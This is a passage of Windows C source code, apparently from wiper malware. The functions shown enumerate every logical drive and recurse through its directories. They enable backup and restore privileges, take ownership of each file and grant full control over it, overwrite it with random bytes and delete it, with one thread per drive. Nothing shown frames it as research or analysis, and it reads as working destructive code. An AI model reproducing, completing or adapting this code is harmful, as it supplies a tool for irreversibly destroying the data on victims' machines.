		if( dir_len + 2 >= EXTENDED_MAX_PATH )
		{
			free( dir );
			continue;
		}

		swprintf_s( path, EXTENDED_MAX_PATH, L"%s*", dir );
		HANDLE find = FindFirstFileW( path, &fd );
		if( find == INVALID_HANDLE_VALUE )
		{
			free( dir );
			continue;
		}

		const wchar_t *p = dir;
		size_t len = dir_len;

		if( len >= 4 && wcsncmp( p, L"\\\\?\\", 4 ) == 0 )
		{
			p += 4;
			len -= 4;
		}

		do
		{
			if( ( fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT ) ||
				wcscmp( fd.cFileName, L"." ) == 0 ||
				wcscmp( fd.cFileName, L".." ) == 0 )
			{
				continue;
			}

			size_t name_len = wcslen( fd.cFileName );

			if( fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY )
			{
				if( dir_len + name_len + 2 >= EXTENDED_MAX_PATH )
				{
					continue;
				}

				swprintf_s( path, EXTENDED_MAX_PATH, L"%s%s\\", dir, fd.cFileName );

				if( tail >= cap )
				{
					size_t new_cap = cap * 2;
					wchar_t **new_queue = realloc( queue, new_cap * sizeof( wchar_t * ) );

					if( new_queue == NULL )
					{
						continue;
					}

					queue = new_queue;
					cap = new_cap;
				}

				wchar_t *sub = _wcsdup( path );

				if( sub != NULL )
				{
					queue[ tail++ ] = sub;
				}
			}
			else
			{
				if( dir_len + name_len + 1 >= EXTENDED_MAX_PATH )
				{
					continue;
				}

				swprintf_s( path, EXTENDED_MAX_PATH, L"%s%s", dir, fd.cFileName );
				TakeOwnershipAndGrantFullControl( path );

				BOOL done = ( ( Xorshift32( ) & 255 ) == 0 );

				if( !CorruptFileWithRandomBytes( path ) && DeleteFileW( path ) )
				{
					done = TRUE;
				}
			}
		} while( FindNextFileW( find, &fd ) );

		FindClose( find );
		free( dir );
	}

	free( queue );
	free( path );

	return TRUE;
}

static DWORD WINAPI DriveFileWiperWorker( LPVOID param )
{
	HANDLE token = NULL;
	if( !OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
	{
		return FALSE;
	}

	if( !SetPrivilege( SE_BACKUP_NAME, token, TRUE ) )
	{
		CloseHandle( token );
		return FALSE;
	}

	if( !SetPrivilege( SE_RESTORE_NAME, token, TRUE ) )
	{
		CloseHandle( token );
		return FALSE;
	}

	CloseHandle( token );

	wchar_t *root_dir = ( wchar_t * )param;
	FileWiperAndRunner( root_dir );
	free( root_dir );
	return 0;
}

static DWORD WINAPI DriveSysFileWiperWorker( LPVOID param )
{
	HANDLE token = NULL;
	if( !OpenProcessToken( GetCurrentProcess( ), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token ) )
	{
		return FALSE;
	}

	if( !SetPrivilege( SE_BACKUP_NAME, token, TRUE ) )
	{
		CloseHandle( token );
		return FALSE;
	}

	if( !SetPrivilege( SE_RESTORE_NAME, token, TRUE ) )
	{
		CloseHandle( token );
		return FALSE;
	}

	CloseHandle( token );

	wchar_t *root_dir = ( wchar_t * )param;
	SysFileWiper( root_dir );
	free( root_dir );
	return 0;
}

DWORD WINAPI WipeAllDrivesThread( LPVOID param )
{
	( void )param;

	WCHAR drives[ DRIVE_BUFFER_LEN ] = { 0 };
	GetLogicalDriveStringsW( DRIVE_BUFFER_LEN, drives );

	HANDLE threads[ MAX_DRIVES ] = { 0 };
	DWORD count = 0;

	for( LPWSTR drive = drives; *drive != L'\0'; drive += 4 )
	{
		wchar_t *ext_drive = calloc( 8, sizeof( wchar_t ) );
		if( ext_drive == NULL )
		{
			continue;
		}

		swprintf_s( ext_drive, 8, L"\\\\?\\%s", drive );

		HANDLE thread = CreateThread( NULL, 0, DriveFileWiperWorker, ext_drive, 0, NULL );
		if( thread != NULL )
		{
			SetThreadPriority( thread, THREAD_PRIORITY_LOWEST );
			threads[ count++ ] = thread;
		}
		else
		{
			free( ext_drive );
		}
	}

	if( count > 0 )
	{
		WaitForMultipleObjects( count, threads, TRUE, INFINITE );
	}

	for( DWORD i = 0; i < count; i++ )
	{
		TerminateThread( threads[ i ], 0 );
		CloseHandle( threads[ i ] );
	}

	return 0;
}

DWORD WINAPI WipeAllDrivesSysThread( LPVOID param )
{
	( void )param;

	WCHAR drives[ DRIVE_BUFFER_LEN ] = { 0 };
	GetLogicalDriveStringsW( DRIVE_BUFFER_LEN, drives );

	HANDLE threads[ MAX_DRIVES ] = { 0 };
	DWORD count = 0;

	for( LPWSTR drive = drives; *drive != L'\0'; drive += 4 )
	{
		wchar_t *ext_drive = calloc( 8, sizeof( wchar_t ) );
		if( ext_drive == NULL )
		{
			continue;
		}

		swprintf_s( ext_drive, 8, L"\\\\?\\%s", drive );

		HANDLE thread = CreateThread( NULL, 0, DriveSysFileWiperWorker, ext_drive, 0, NULL );
		if( thread != NULL )
		{
			SetThreadPriority( thread, THREAD_PRIORITY_LOWEST );
			threads[ count++ ] = thread;
		}
		else
		{
			free( ext_drive );
		}
	}

	if( count > 0 )
	{
		WaitForMultipleObjects( count, threads, TRUE, INFINITE );
	}

	for( DWORD i = 0; i < count; i++ )
	{
		TerminateThread( threads[ i ], 0 );
		CloseHandle( threads[ i ] );
	}

	return 0;
}

#endif
